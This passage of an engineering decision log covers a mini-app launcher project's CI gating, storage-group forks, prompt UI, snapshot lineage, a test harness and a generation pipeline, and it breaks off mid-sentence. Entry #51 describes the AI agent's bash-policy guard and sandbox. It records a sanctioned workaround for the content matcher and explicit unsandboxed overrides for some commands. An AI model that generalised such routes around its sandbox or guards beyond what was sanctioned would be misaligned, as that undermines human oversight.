### 51. The absent-result rule binds runbooks, and a finding is re-measured at dispatch `[BUILT — openspec: harden-closure-lane; resolves #50 D2's open question; reverses this change's own design D3]`

**Context.** `harden-gate-preconditions` (#50) removed "a partial success reported as success" from the gate's *scripts*. This change applies the same rule one layer up, to the closure **runbook** — the last thing that runs before a change reaches `main`, and the only step whose output a human acts on directly. Four findings were carried in from a supervised closure run. Re-measuring them at dispatch invalidated one and surfaced a fifth that no artifact had predicted, which is itself the most transferable result here.

**D1 — a markdown step is subject to the absent-result rule, and the way to bind it is to give it an exit code.** Closure step 12c said only "Quality gate GREEN → (e)". It never defined GREEN, so the natural implementation was "nothing reports pending" — and in the window between a push and CI registering, `gh pr checks` prints `no checks reported on the '<branch>' branch` **and exits 0**. That window satisfied the condition and read as a pass, so the PR could be flipped ready before a single check ran. Prose cannot be red-checked, so the stop condition was extracted into `scripts/fixloop.sh checkverdict <tool-rc> <output-file>` (0 settled-pass / 8 pending / 9 settled-fail / 2 unreadable output file; a missing argument exits 1 via the shell's `${N:?}` check, as everywhere else in that script — both safely distinct from the three verdicts). It settles only when at least one check exists **and** every one carries an explicit terminal verdict. The tool's own exit code is reported but never trusted alone — it is 0 both when everything passed and when nothing exists, which *is* the defect. An **unrecognised** state token also classifies as pending and is named in the output, so a future `gh` verdict string becomes a loud pending rather than a silent green.

**D2 — re-measure a finding at dispatch; research measures a moment, a proposal is acted on later.** Finding F2 held that the bash policy denied `git fetch origin` / `git pull --ff-only origin main` although the docs called them relaxed for the main thread. It was honestly researched and correctly measured — and was **already false** when implementation began. `git blame` puts the relaxation at `bash-policy.sh:164-179`, landed by `511f024b` on 2026-07-26 12:59 *during the very closure session F2 was observing*, by the concurrently-active `automate-closure`. Implementing either branch of the open question would have enshrined a documentation error or, worse, re-broadened a security deny for no cause. Four commands at dispatch caught it. **Standing rule:** for any finding whose evidence is an observed denial, permission, or exit code, the dispatcher re-runs the observation before acting on it.

**D3 — a denial that names a cause other than its trigger is a documented hazard class, not a one-off.** What actually denied those commands is the **compound exclusion** at `bash-policy.sh:170`: the relaxation drops any command containing `&`, `;`, `|`, a backtick, `$(`, `>`, `<` or a newline, and the resulting message blames the *network* rule with no hint that compounding was the trigger. A pipe as innocent as `| tail -3` is enough. That is how F2 concluded the hook had regressed. Three such behaviours are now collected in `docs/harness.md` §4.1 with their real triggers — all three fail-closed and correct, all three misleading if met cold. The related content-matcher friction (F2b: a heredoc body, a `--body` description, or a `grep` **pattern** denied for the vocabulary it carries) is documented with its sanctioned workaround — pass the text through a file (`--body-file`, `git commit -F`, the Edit tool) — and with an explicit warning that rewording prose until the guard stops firing is the one response to avoid. *Rejected:* exempting content from the matcher, which would require the hook to parse quoting well enough to know what is content; getting that wrong is a real bypass.

**D4 — `gh`'s sandbox failure is a trust-store failure, which resolves #50 D2's open question.** #50 D2 recorded the blocked `gh` as filesystem-independent and therefore unexplained by the `.claude/**` guard. It is not filesystem-independent. Sandboxed `gh` fails with `tls: failed to verify certificate: x509: OSStatus -26276` — `errSecInternalComponent`, a macOS **Keychain** error — because `gh` verifies TLS through the system trust store via the Security framework, which the sandbox denies; unsandboxed the identical command exits 0, and `git`'s `osxkeychain` credential helper fails the same way (`failed to store: 100001`). It is an **access failure presenting as an egress block**. Consequences: `excludedCommands` was never the lever and adding entries there cannot fix it; every closure `gh` call needs an explicit per-command unsandboxed override; and `apply.md` step 12's claim that "the sandbox carve-outs give them egress + the credential path" was false and is corrected. Measured identically for the main thread and for a subagent, so not an agent-identity effect.

**D5 — closure's ancestor check stays local, reversing this change's own design D3.** D3 had proposed replacing `git merge-base --is-ancestor main integration/<id>` with the provider's mergeability query, on the stated ground that the local check was unrunnable. It is not: it returns `rc=0` from the main thread and is not in the tier-1 deny list at any position. D4 then removes the remaining argument — the local check runs **inside the sandbox with no override**, while any `gh` query cannot run there at all. Swapping a sandbox-runnable gate for one requiring an elevated environment is a regression in exactly the step that gates the ready flip. Recorded in `docs/harness.md` §4.2 with its reason, so a later reader does not "simplify" it back.

**D6 — a tool that refuses its own runbook's documented input is the defect.** `scripts/fixloop.sh park` accepted only `fix/*` and `chain/*`, while the runbook instructs parking a run's staging branch; the one real staging park was therefore hand-rolled, reproducing the command's own note format by eye. `park` now accepts `integration/*`. A staging park emits a resume section whose ancestry caveat is **computed before the rename**, in both directions — a warning stapled on unconditionally is noise the next reader learns to skip; a measurement is not. Widening an accepted-input set is the change that silently becomes "accept anything", so the refusal path is asserted alongside, including that a refused park writes **no** note.

**D7 — record the unexercised, do not speculatively fix it.** Closure step 12d (Sonar findings → nested `/fix-loop` → re-push) was skipped by the first supervised run because SonarCloud was green on every push. It is *unexercised, not known-broken*. `docs/harness.md` §11 now says so, so "supervised closure passed" is not read as "every closure step is validated". Same posture for the `.git/config` residue a sandboxed branch deletion leaves behind: the write is denied, the command still exits 0, the stale `[branch "…"]` section cannot be removed in-session (`git config` is tier-1 denied for every caller), so teardown documents it as expected and cosmetic rather than pretending it is preventable.

**D7 AMENDED, 2026-07-28 — the residue *is* preventable, and "cosmetic" understates it.** Recorded here rather than by editing D7, because this log is append-only. Measuring the accumulated state hours after D7 landed found **28 of 30 `[branch]` sections describing branches that no longer exist**, and the same session had unwittingly run the controlled experiment: five branch deletions performed **unsandboxed** left *nothing* behind, while the single sandboxed one stranded its section and printed `could not lock config file .git/config`. So the remedy is not "expect it" but "delete unsandboxed" — which costs nothing, since every deletion site already sits inside a step needing an unsandboxed context for `.claude/**`. And the per-instance "cosmetic" verdict hid a cumulative one: the residue grows by one section per `chain/*` branch **plus** one per `integration/*` branch per run, with nothing able to prune it in-session. The instruction now lives once in `docs/harness.md` §11 with pointers at all four runbook deletion sites (`/opsx:apply` steps 9 and 12g, `/fix-loop` step 8, `/git-cleanup` teardown) and in the two scripts that *print* deletion commands. Note the limit: `worktree-*`/`wf_*` branches are deleted by agent-runtime machinery no runbook here controls, so this reduces the growth rather than stopping it. **The generalisable lesson is the one D7 got wrong: "cannot be prevented" was inferred from a single observation of the failure, never from an attempt to avoid it.** A constraint should be tested before it is documented as permanent — the same discipline D2 states for findings, applied to remedies.

**D8 — the runbook was validated by running it, and that caught what 66 green assertions could not.** This change's own closure executes step 12c, the step it rewrote. Doing so surfaced **F6**: `$TMPDIR` is remapped by the sandbox, so the step's capture (`gh`, which requires an unsandboxed context per D4) and its classification (`checkverdict`, which does not) resolved *different* directories, and the classifier could not read the file the capture had just written. The fixture suite could never have caught it — the fixture hands `checkverdict` a path it wrote itself, in one context. **What made the failure safe is the part worth keeping:** `checkverdict` exited **2** (unreadable file → `die`), not 0. A predicate that treated "no rows parsed" as a pass would have reported SETTLED PASS on a file it never opened — F1 reincarnated inside the code written to remove F1. The `[ -r "$outfile" ]` precondition is what made an unreadable input a *usage error* rather than a verdict, and step 12c now states that both commands run in the same sandbox context and that **exit 2 is never a verdict**. Corollary observed in the same closure: the set of required checks **grew between polls** (SonarCloud did not exist at the first poll and was already passing at the second), so "every check I can currently see has passed" is not the same claim as "every required check has passed" — the predicate re-counts each poll rather than concluding on a set it saw earlier.

**Verification:** `fixloop preflight` suite grown to 66 assertions, wired into `scripts/gate.sh`. Both fixes red-checked against real behaviour before landing: F1 against the **naive predicate the runbook's prose actually describes** (38 passed / 7 failed, failing on exactly the absent, empty and unrecognised cases while all four correct-behaviour cases passed — so the suite discriminates the defect rather than merely detecting unwritten code); F3 against the **committed** `park` in a throwaway fixture (`rc=2`, `park expects a fix/* or chain/* branch, got 'integration/run'`). Observed output recorded verbatim in the change's `progress.md`. Negative controls throughout: the settled-pass case proves an always-pending predicate would fail; the refusal case proves the park widening is not "accept anything".

### 52. `linked-apps-data-model` built — storage groups let a fork share the founder's database `[BUILT — desktop gates green; on-device acceptance (task 5.2) RECORDED 2026-07-28 — supersedes #43b D8, realizes #48's F1 deferral]` `[renumbered from #49 at closure, 2026-07-28 — this run was cut before automate-closure landed and both appended a #49; automate-closure keeps 49 because #50 already cites it]`

**Supersedes #43b D8.** D8 read: "the runtime ENGINE appId is always the launcher id, so a fork gets its own user data even sharing a repo." That was correct while sharing could only be accidental; it is reversed now that the owner has made coordinated sharing the product default for rewind continuations (#48's deferred F1 fix). The two-id model (D2, launcher id vs. store `appId`/`lineageId`) is otherwise unchanged.

**D1 — storage group id = the founding entry's launcher id, carried in a new optional `InstalledApp.storageGroupId`.** `StoreAccess.engineAppId(entry)` becomes `entry.storageGroupId ?? entry.id` — the same `(a.storeId ?? a.id)` idiom `AppIndex.refCount` already uses for shared version-store repos, so both shared resources resolve and refcount identically. Absent field = own database = prior behavior; no migration for existing installs. Recorded only at creation time and immutable thereafter — no API mutates it post-creation, no join/leave/unlink in v1 (clone/unlink post-v1). Grouping is transitive through the founder only: forking a fork with `shareData: true` resolves to the ORIGINAL founder's id, never re-rooted at an intermediate entry. Host-mediated only: a bundle never sees or chooses an appId, and no syscall carries it — zero sandbox/bridge/transport change.

**D2 — sharing is decided at creation time only; membership is immutable.** `StoreAccess.fork` gains `opts?: { shareData?: boolean }` (extended, not replaced — every pre-existing call site is unaffected). Explicit Fork asks via a two-option sheet ("Use the same saved data" / "Start fresh", copy vetted against the product-verbs guard) shown only when the user taps Fork. The rewind-continuation path (future prompt-flow change, roadmap #7) calls `fork(originalEntry, undefined, { shareData: true })` silently, by design — it never asks. No join/leave/unlink exists in v1.

**D3 — refcounted delete mirrors the existing repo pattern in the same function.** `AppIndex.storageRefCount(groupId)` counts entries resolving to the group (`(a.storageGroupId ?? a.id) === groupId`), the same idiom as `refCount`. `StoreAccess.remove` computes the group before removing the index entry, always removes the index entry, and calls `deleteStorage` only when the post-removal refcount is zero — independently of the version-store repo's own refcount, since a storage group and a repo need not share membership. Works founder-first or sharer-first: the db file is dropped exactly when the last resolving entry is gone, and it stays named after the founder's id even when the founder itself is gone first — a name, not a liveness claim. Refcount is derived by counting the index, never stored, so there is nothing to drift.

**D4 — collision behavior is specced and tested, not rebuilt.** A shared-group member whose schema artifact conflicts with the accumulated `_meta` union (same burned field ID, different type/tombstone meaning) already fails closed pre-delivery via the EXISTING `engine.open` → `diffSchemas` guard (#38/#40) — no new detection code. This surfaces as a structured `StorageEngineError` that the launcher renders as honest product copy on its existing launch-failure surface (`HostState.launchFailed` → `MiniAppView`) rather than a crash. Divergent same-named fields under distinct burned IDs coexist by design — they are distinct fields, not a conflict.

**D5 — the #11 allocation contract, recorded here and enforced when #11 is proposed.** For any entry carrying `storageGroupId`, generation MUST source `appliedSchema` from the live engine's accumulated `_meta` union (never the app's own snapshot artifact) and allocate new burned field IDs past the union's max. Divergent same-named fields across lines remain permitted and distinct. Rationale (owner-ratified): allocation is artifact-author-side and serialized through one device, so monotone-past-union is collision-free in practice, and the D4 guard catches the residual. **UUID field IDs are noted as the escape hatch** if generation ever becomes concurrent — rejected for v1 because it would rework the settled #38/#40 engine scheme for insurance v1 doesn't need.

**Verification:** `npm run launcher:test` green (storage-group resolution, fork-with-`shareData` group inheritance and immutability, `storageRefCount`, founder-first and sharer-first delete orders, the fork-question sheet wired to `access.fork`, the collision fail-closed pair, the divergent-IDs-coexist case, and the product-verbs guard over the new sheet copy). No storage-engine, CSP, sandbox, or bridge changes. On-device acceptance (task 5.2 — fork with shared data, mutual read/write, delete founder then sharer, verify file lifecycle) is attended/human-run and updates this entry's status tag once recorded.

**Not in this change:** join/leave/unlink of an existing group, DB clone, and the #11 allocation contract's actual implementation (recorded here, built when #11 lands) — all deferred.

**Deferred, recorded at closure (reviewer LOW, 2026-07-28).** D2's share-vs-fresh sheet is wired to the HomeScreen Fork affordance only. History's "Make this version its own app" (`HistoryScreen.forkFromVersion` → `access.fork(app, snapshot.id)`) passes no `opts`, so it silently creates the new app with its own database — the pre-change default. The reviewer read D2's "explicit Fork asks" as the HomeScreen affordance and rated this LOW rather than a defect: the behavior is byte-identical to pre-change and conservative (a user can lose no data by not sharing, only by sharing unintentionally). Deliberately left as-is for v1; the fix, when a later change wants it, is to ask the same sheet at this call site — the `opts` parameter is already there for it.

### 53. `prompt-flow-ux` built — the prompt screen, two-stage rewrite preview, staged generation UI, and the delivery/continuation decision `[BUILT — desktop gates green; on-device acceptance (task 7.2) PENDING]`

**Context.** Wires #7 of the v1 roadmap: the phone-side prompt experience (new-app and edit flows) against #8's stub server and #52's storage-group model, with `LauncherRoot` as the orchestrator per the existing `onFork`/`onDelete` shape.

**D1 — four new `Screen` union variants, orchestration stays in `LauncherRoot`.** `prompt` / `rewrite-preview` / `generating` / `failure` are presentational components (`PromptScreen`, `RewritePreviewScreen`, `GeneratingScreen`, `FailureScreen`); each carries an optional `editing: InstalledApp` (absent = new-app flow off the home tile, present = per-app "Prompt again"). The async SSE loop, abort wiring, and the install/update/fork decision (D5) live in `LauncherRoot`'s handlers alongside the existing async handlers — a dedicated orchestrator hook module was considered and rejected as unwarranted ceremony for four sequential steps with no branching reuse elsewhere.

**D2 — `generation-client.ts`: a small injectable SSE client, no new dependency.** `getDeviceId(kv)` (read-or-generate-and-persist `whim.device:v1`, UUID-v4-shaped via `crypto.randomUUID()` feature-detected, `Math.random` fallback — anonymous metering, not a security boundary, so non-cryptographic is acceptable and avoids a new native dependency), `rewritePrompt`, and `generateApp` (parses the server's `event:`/`data:`/`id:`/blank-line SSE framing directly off the fetch `Response.body` reader — no `EventSource`, since POST+body isn't representable in it). **`@whim/contract` is imported type-only**: zod's dist uses `export * from` namespace syntax RN's babel config can't transform, so importing the zod schema *values* would break `guard:metro`; `generation-client.ts` instead validates `DeviceIdError`/`RewriteResponse`/`GenerationEvent` with local hand-rolled structural guards mirroring `contract/src/index.ts`'s shapes field-for-field — observable error-kind behavior is unchanged from a zod-backed implementation. `fetchImpl` is injectable so `launcher:test` can supply canned `Response` objects with no real HTTP server.

**D3 — server address is a manually entered Settings field (`whim.server-url:v1`), not a build-time env var.** Persisted like `ThemePref` in the same `whim.launcher` KVBackend, sanitized the same way (invalid/absent falls back to `undefined`, never throws); unset shows an honest inline message rather than a network error. A `react-native-config` build-time var was rejected as disproportionate native/build-config surface for a LAN-dev-only v1 feature one person configures once.

**D4 — rewrite preview is one plain-English editable string, no intent/SDK-detail split.** The later control-modes distinction (§10.1, post-v1) is out of scope; the preview screen is a single `TextInput` seeded with the server's rewritten text, original shown small/muted above for context, and the (possibly user-edited) text is what `GenerateRequest.prompt` carries on approve.

**D5 — delivery: tip detection decides install vs. update vs. silent fork-continuation.** On a terminal `result`: new app → `access.install`, navigate to the fresh entry. Edit at tip (`isAtTip`, D6, true) → `access.update` on the same lineage. Edit behind tip (the user restored an old version via History, then re-prompted) → `access.fork(editing, undefined, {shareData:true})` (no share/fresh question — decision #52 D2, rewind continuations share by default) then `access.update` on the fork, landing a new tile on Home sharing the original's data. `GenerateRequest.app` for edit cases is built from `editing`'s current active snapshot via the new `activeSource` read (D7).

**D6 — `isAtTip` lives in `history-logic.ts`, reusing #6's F1-safe listing split.** `isAtTip(access, app)` compares `listVersions(access, app)[0]?.id` against `access.activeId(app)` — the same fork-vs-original branching (`history()` for forks, `timeline()` for originals) #6 already ships and tests, rather than a second, differently-buggy tip check. "At tip" = "matches what the History screen's own top row already shows as current."

**D7 — `StoreAccess` gains `update()` and `activeSource()`; `install`/`update` both write `schema.json`.** `update(entry, {record, bundleSource, schemaJson?, prompt})` snapshots `bundle.js` (+ `schema.json` when supplied) onto the entry's existing lineage and updates the index record in place; `InstallSpec` gained the matching optional `schemaJson?`. This makes #6's dormant `history-logic.ts` schema-diff annotation non-vacuous for the first time — no #6 behavior change, only its input stops being permanently absent. **Recorded limitation:** `activeSource()` reads the same `bundle.js` artifact `activeBundle` does — the store only ever tracked one artifact, so v1's edit flow re-sends the *compiled bundle text* as `GenerateRequest.app.source`, not original TypeScript. Honest given the wire type only requires a string and the stub pipeline doesn't interpret it; #11 (whose `Pipeline` will actually read `app.source`) must either track a `source.ts` artifact by then or accept this.

**Verification:** `npm run launcher:test` green (the four screens, `generation-client`'s SSE parser and error-kind matrix against canned `Response` objects, `isAtTip`, `update`/`activeSource`, the install/update/fork delivery matrix, product-verbs guard over the new copy). No storage-engine, CSP, sandbox, or bridge changes. On-device acceptance (task 7.2 — prompt a new app end to end against a real LAN server, edit an existing app at tip, edit behind tip and confirm a new shared-data tile appears) is attended/human-run and updates this entry's status tag once recorded.

**Not in this change:** control-modes selector (§10.1, post-v1), examples-library UI (§9, post-v1), voice/in-app STT (OS dictation only), source-artifact tracking for `activeSource` (deferred to #11, per D7).

### 54. `snapshot-lineage-identity` built — per-snapshot lineage stamping makes `timeline`/`rollback` lineage-correct `[BUILT — desktop gates green; on-device acceptance (task 5.2) PENDING; corrects #48's F1 note]`

**Corrects #48.** F1 recorded the pure-DAG-ancestry over-inclusion (non-diverged fork, rolled-back original) as "deferred to `linked-apps-data-model`." That was wrong: `linked-apps-data-model` (#52) built storage-group sharing — whether a fork's SQLite database is its own or shared with its founder — which is orthogonal to F1's `timeline`/`isSameLine` lineage-correctness gap. F1 is fixed by this change instead; the launcher's interim `history()`-for-forks guard (#48 D2) is retired.

**D1 — lineage stamp = a commit-message trailer written at `snapshot()`.** `snapshot()` reads the creating lineage via `git.currentBranch({fullname:false}) || 'main'` (already used by `rollback`) and appends a sentinel-delimited trailer (ASCII Record Separator `\x1e`, not typable — a user prompt whose prose happens to look trailer-shaped round-trips byte-identically) to the commit message. Chosen over a per-lineage snap-tag namespace (would change the user-visible global `gN` id sequence) or a per-lineage reflog of ref movement (new drift-prone persistent state). Every read site that builds `Snapshot.prompt` (`history`, `timeline`, `snapshotContent`) strips the trailer before returning it — the lineage id never appears in any returned value, prompt text, or error message.

**D2 — lineage-correct predicate: ancestors always kept, descendants gated by their own stamp.** `timeline()` keeps a DAG-same-line candidate iff it is an ancestor of (or equal to) the active tip, OR it is a descendant whose stamped creating lineage equals `git.currentBranch() || 'main'`. `rollback()` gates identically. An ancestor's own creation-time lineage is irrelevant — shared history predates any split. A descendant (roll-forward candidate) is only valid if it was actually created as a continuation of the active lineage; a sibling fork's commit, or the original's commit made after this lineage forked away, is excluded/refused even though it is DAG-reachable. Fixes both #48 F1 cases: a non-diverged fork no longer shows the original's later snapshots, and a rolled-back original no longer shows the fork's snapshots.

**D3 — legacy fallback, no migration.** An un-stamped commit (any pre-existing repo or seed fixture) is treated as lineage `'main'` — every seed path installs on `main`. Pure runtime fallback; no backfill pass rewrites old commits.

**D4 — the launcher's interim fork guard is retired.** `history-logic.ts`'s `app.storeId != null ? history() : timeline()` branch existed only to hedge against F1's over-inclusion for fork entries; with `timeline()` itself lineage-correct, it now calls `access.timeline(app)` unconditionally for every entry (fork or original), giving forks full roll-forward with no cross-lineage leakage.

**Verification:** `npm run vstore:test` green (new `§lineage-stamp:*`/`§lineage-correctness:*` cases: trailer recorded at `snapshot()`, byte-identical round-trip for a trailer-shaped prompt, the two F1 exclusion cases, off-lineage `rollback()` refusal, legacy fallback — 112 checks passed, up from 98). `npm run launcher:test` green (guard removal, unconditional `timeline()` call). On-device acceptance (task 5.2) is attended/human-run and updates this entry's status tag once recorded.

**Not in this change:** performance benchmarking at 1000+ generations (bounded by `historyLimit`, expected to stay within #39's interactive budget at expected depths, not separately measured).

### 55. `synthetic-run-harness` built — server-side "run + observe" harness productionizes the invariants boot recipe into one candidate-in/report-out library `[BUILT — desktop gates green; no on-device component (Node/Chromium dev-tooling, not an app-facing change)]`

Roadmap #10 / decision #42. Lands as `synthrun/`, a plain top-level directory (the `checks/` precedent — dependency-light, no workspace entry, `guard:metro`'s byte-size surface untouched). One call, `RunCandidate = (source, opts?) => Promise<RunReport>` (`synthrun/contract.ts`), composes: a candidate builder mirroring `build/build.mjs`'s esbuild contract byte-for-byte (pinned drift tripwire); the unmodified production runtime page (`build/assemble.mjs`, `runtime-artifacts.json`); trusted-vantage observation; the real capability gate/dispatcher/registry over an ephemeral per-run `:memory:` engine; and a bounded interaction sweep with nav-aware screen coverage plus cold-mount for unreached screens. `invariants/` and `build/*` stay strictly read-only.

**Harness placement.** A plain top-level directory, not a new npm workspace (D5, `handoff/harness-core.md`) — importable by `server/` later (#11) without adding a `guard:metro` proof obligation. Runtime-observed diagnostic kinds (`runtime_throw`, `unhandled_rejection`, `mount_timeout`, `run_truncated`, `containment_failure`, `unreachable_screen`, plus the launch-failure kinds `missing_schema`/`launch_failed` a live `launchApp` refusal needs — task 5.1 widened the spec's explicit six by two, both already members of the runtime/engine kind-string space, never minted ad hoc) are added additively to `checks/contract.ts`'s closed `DIAGNOSTIC_KINDS` — the one central vocabulary, never a second one.

**Gate-never-faked.** Every failure-grade signal is trusted-vantage: the nonce-authenticated `delivery`/`paint`/`error`/`probes` frames plus CDP-level `Runtime.exceptionThrown`, never the candidate's own self-reports (a hostile bundle can forge a `postMessage`, F4 — it is rejected, never adopted). The capability gate, dispatcher, and registry are the exact production modules from `src/host/bridge`, unmodified; denials are collected host-side at the dispatch function so a candidate `.catch`ing and swallowing a rejected promise cannot hide a denial from the report. `cues.*`/`diag.*` validate through the real gate and then record instead of acting (no hardware server-side) — nothing above the authorization boundary is stubbed.

**Watchdog policy.** Three independent layers, each an explicit named outcome, never a silent catch: a mount budget (no paint in time ⇒ `mount_timeout`), a per-action quiet-window settle with a hard cap (a heuristic only — a legal `interval` never produces a diagnostic), and a total wall-clock budget (hard page kill ⇒ `run_truncated`). The runtime page itself stays watchdog-free — the product surface is never changed to ease testing.

**Measure-don't-budget.** Every report carries per-stage timings (build, boot, mount→paint, sweep, per-screen); v1 enforces no numeric latency budget beyond the watchdog itself — #11's repair loop is expected to set empirical budgets from the timing data this harness now produces, not from a guess baked in here.

**Verification:** `node synthrun/test/run.mjs` green — 75 checks: the build-contract drift tripwire (+ its red-check), trusted-vantage collectors/watchdog against hostile fixtures (throw-on-mount with a source-mapped line, never-settling mount, a legal forever-`interval`, a forged verdict, total-budget overrun — each with a non-vacuity red-check), capability wiring (swallowed denial still recorded, cross-candidate isolation, launch-failure-as-diagnostic, a granted capability's own red-check), the interaction sweep (state-minted elements swept once, unreachable-screen cold-mount, cross-run determinism), and the assembled `RunCandidate`'s own end-to-end acceptance: a clean multi-screen fixture (`sdk-navigation`'s `navigation-demo.app.tsx`) and a six-way-hostile fixture yielding exactly its expected diagnostic set, plus a non-vacuity red-check. `npm run checks:test` still green (`DIAGNOSTIC_KINDS`'s closed-vocabulary self-test updated for the eight additive runtime-observed kinds). Script wiring (`npm run` entry) is Class-2 `package.json` — flagged for human application, meanwhile runnable directly as `node synthrun/test/run.mjs`. **Applied attended 2026-07-31** (`synthrun:test` in `package.json`), which is what completed task 5.3; the suite stands at 82 checks. **Deviation from the record, deliberate:** the record said to add the `check` line to `scripts/gate.sh`, but `synthrun` launches headless Chromium (`chromium.launch()`, `synthrun/session.ts`) and `gate.sh`'s own contract is "NO Metro, NO headless Chromium — those live in gate-full.sh". The check went into `scripts/gate-full.sh` instead, beside `invariants`/`bridge-invariants`/`generation-e2e` — matching how #56's own browser-backed suite was wired, and keeping the `mount_timeout` race above off the inner loop.

**Recorded limitation:** chain 2's `mount_timeout` hostile fixture (a synchronous top-level hang long enough to itself block the outer page's `load` event) races `EarlyObservers.finish()`'s async relay setup against the candidate's own double-rAF paint message — a race independent of `mountBudgetMs`, so no budget widening fully eliminates it; a stability widening (500ms→800ms) was applied and reduces but does not guarantee-eliminate the flake. A structural fix (moving relay setup earlier, into the CDP-only phase) is out of scope for the chain that found it and is left for a future pass. **Sharpened 2026-07-31 (closure):** the race framing understates it. `FIXTURE_MOUNT_HANG`'s hang is *bounded* at `HANG_MS = 1200` (deliberately, so a failed assertion cannot wedge the suite), and `page.goto` does not resolve until the hang is over — so the observation window opens at hang-end and the candidate posts its double-rAF `paint` roughly two frames later, comfortably *inside* the 800ms budget. The assertion "no paint frame had arrived when the budget fired" is therefore true only when the relay override is installed too late to receive that paint: **the test passes because a message is lost, not because no paint occurs.** Widening the budget cannot help (the window always opens at hang-end, no matter how large `HANG_MS` is) — which is why the 500→800ms widening did not eliminate it. A real fix has to open the trusted-vantage relay *before* navigation (e.g. `waitUntil: 'commit'` plus early relay install) so an unbounded, genuinely never-painting fixture becomes usable. Until then the suite runs in `gate-full.sh`, not `gate.sh` (below), so the flake gates once per change rather than once per attempt.

**Not in this change:** behavioral ("does the counter actually count") assertions — eval Tier B, #12; device execution or any pipeline/server wiring — #11; a `data-*` enumeration marker, should CDP-role enumeration ever prove ambiguous for some SDK component (flagged to a human, not smuggled in here).

### 56. `generation-loop` built — the real, bounded generation pipeline replaces the stub behind the unchanged `Pipeline` seam `[BUILT — desktop gates green; on-device acceptance (task 7.6) PENDING]`

Roadmap #11. Wires everything #7 (`prompt-flow-ux`), #8 (`generation-contract`/`generation-server` skeleton),
#10 (`synthetic-run-harness`), and `static-checks` already built into one composition: `server/src/
generation/` — `model.ts` (the OpenRouter-backed `ModelClient` seam + env-sourced `ModelRoster`), `prompts/`
(disk-backed SDK reference + curated few-shot inputs, four message builders), `plan.ts` (the internal,
mechanically-validated `Plan`), `machine.ts` (the bounded state machine over injected `CheckStage`/
`BuildStage`/`RunStage`/`Clock`), `stages/{check,build,run}.ts` (the concrete stages), `record.ts` (one-
extraction `WireAppRecord` assembly), `reconcile.ts` (post-abort usage reconciliation), and `index.ts`
(chain 7's composition root).

**D1/D2 — the pipeline is a new subtree behind the unchanged `Pipeline` interface; only the composition
root imports concrete implementations.** `server/src/pipeline.ts` is untouched — its `Pipeline` interface
and `createStubPipeline` stay verbatim, keeping the LAN UI lane alive behind `WHIM_PIPELINE=stub`. `machine.
ts` depends on nothing concrete; `server/src/generation/index.ts` is the one file wiring the real
`OpenRouterClient`, `runStaticChecks`, `buildCandidateSource`, and one process-lifetime `SynthRunSession`.

**D3/D4 — one LLM seam, one bounded state machine.** `ModelClient`/`ModelRoster` are the only way the
pipeline reaches a model, read from the environment (`WHIM_REWRITE_MODEL`/`WHIM_ENGINEER_MODEL`/
`OPENROUTER_API_KEY`) with typed, actionable errors (`ModelRosterEnvError`, `MissingApiKeyError`) naming
every missing variable — never a hard-coded id. `PLAN → GENERATE → CHECK/RUN ⇄ REPAIR → DELIVER/FAILED` is
structural: `planAttempts=2`, `repairAttempts=3` (at most 4 candidates), both constructor parameters.

**D5 — rewrite stays unary, real-model-backed, honest on failure.** No `rewrite` stage joins the closed
`GenerationEvent` union. `/v1/rewrite` now calls the configured rewrite model for real, meters through the
same `UsageStore`, and returns `502`+`ApiError` on a model failure — it NEVER falls back to echoing the
input prompt as a rewrite (chain 7 red-checked this with an observed edit-run-revert cycle).

**D6 — warnings-delivery divergence, recorded.** A literal reading of harness-diagnostics' "severity SHALL
NOT gate shipping" would let a residual warning fail a run; the resolution instead repairs warnings for at
most one attempt, then delivers a green, warnings-only candidate with the residual `diagnostic` events
already streamed — nothing is suppressed, nothing silently dropped.

**D7/D8 — containment failure is terminal; cancellation is threaded, not raced.** A negative containment
verdict short-circuits immediately, feeding nothing back to the model. The pipeline factory launches one
`SynthRunSession` per process; `synthrun`'s `RunOptions.signal` threads into the SAME cleanup path the
total-budget watchdog uses, so an abort during a run disposes the page/context/slot exactly like a budget
overrun, never leaking one.

**D9 — usage: the route stays the crediting authority; reconciliation closes cancellation carryover (b).**
`Pipeline.run`'s real implementation accepts an optional third `trace: RunTrace` out-parameter (widened
locally in `routes/generate.ts` rather than editing `pipeline.ts`, keeping D1's "untouched" literal); the
pipeline appends each model call's provider generation id as it resolves. The normal path is unchanged
(`interceptUsage` stays the sole crediting authority). On abort — gated on whether `interceptUsage` has
already taken (or started taking) ownership of crediting this run, a flag it sets *before* awaiting
`usageStore.credit` so an abort mid-await is covered too — the route reconciles each recorded id against
OpenRouter's generation-stats endpoint (`openRouterGenerationStatsTransport`) through `reconcile.ts`'s
bounded retry, and credits the result exactly once. **Correction (2026-07-31):** the guard as originally
shipped was "no terminal event was ever streamed," not credit ownership — since `emitCompletion` always
yields `usage` before the terminal, a client disconnecting in that gap (after a normal run's usage was
already credited, before its terminal was observed) hit `reachedTerminal === false` and was double-credited
by reconciliation. Fixed in `routes/generate.ts` by gating on credit ownership directly; see
`fix/double-credit-race`. This supersedes generation-server's prior guarantee ("a stream cancelled
before its `usage` event credits nothing") with "a stream cancelled before any model call credits nothing,
plus reconciliation, with the normal path's crediting never re-run" — cancellation carryover (b), closed.

**D10-D14 — one source of truth per input; the two roadmap carryovers from #52/#53 closed.** Prompt inputs
(SDK reference, few-shot fixtures) are read from disk once at composition-root time, never transcribed. The
plan is internal, mechanically validated, and never crosses the wire. `WireAppRecord` has exactly one
extraction (manifest/schema from the checker, bundle/source-map from the build, source passed through
verbatim) — the model's own claims embedded in comments are never consulted. #52 D5 (the applied-schema
allocation floor) and #53 D7 (edit flow re-sending compiled bundle text as "current source") are both closed
end to end by the chains preceding this one; chain 7 wires `preflightSource` (chain 5's exported-but-unwired
honest-edit predicate) into the composition root so a supplied `app.source` that fails the parse-and-
`defineApp` check is treated as absent, never as "current code."

**D15 — two test lanes.** `npm run server:test` stays Node-only, no browser — 458 checks passed (contract,
server-core, metering, OpenRouter wrapper, prompts, machine, stages), 0 failed. A second, browser-backed
suite (`server/test/e2e.ts`, 31 checks, chain 6) runs the pipeline against the real checker/build/run stages
with a scripted model; it needs Chromium and its `package.json`/`gate-full.sh` wiring is Class-2, recorded in
`pending-class2.md` for human application — run directly meanwhile via `node server/test/e2e.run.mjs`.
**Applied attended 2026-07-31** (`server:e2e` in `package.json`, `check "generation-e2e"` in
`scripts/gate-full.sh`, after `bridge-invariants`); it passes inside the full gate, 31 checks.

**Verification:** `npm run server:test` green (458 checks, up from 152 — the machine/stage/prompt suites
registered for the first time, task 7.5). `./scripts/gate.sh` green. On-device acceptance (task 7.6 — a real
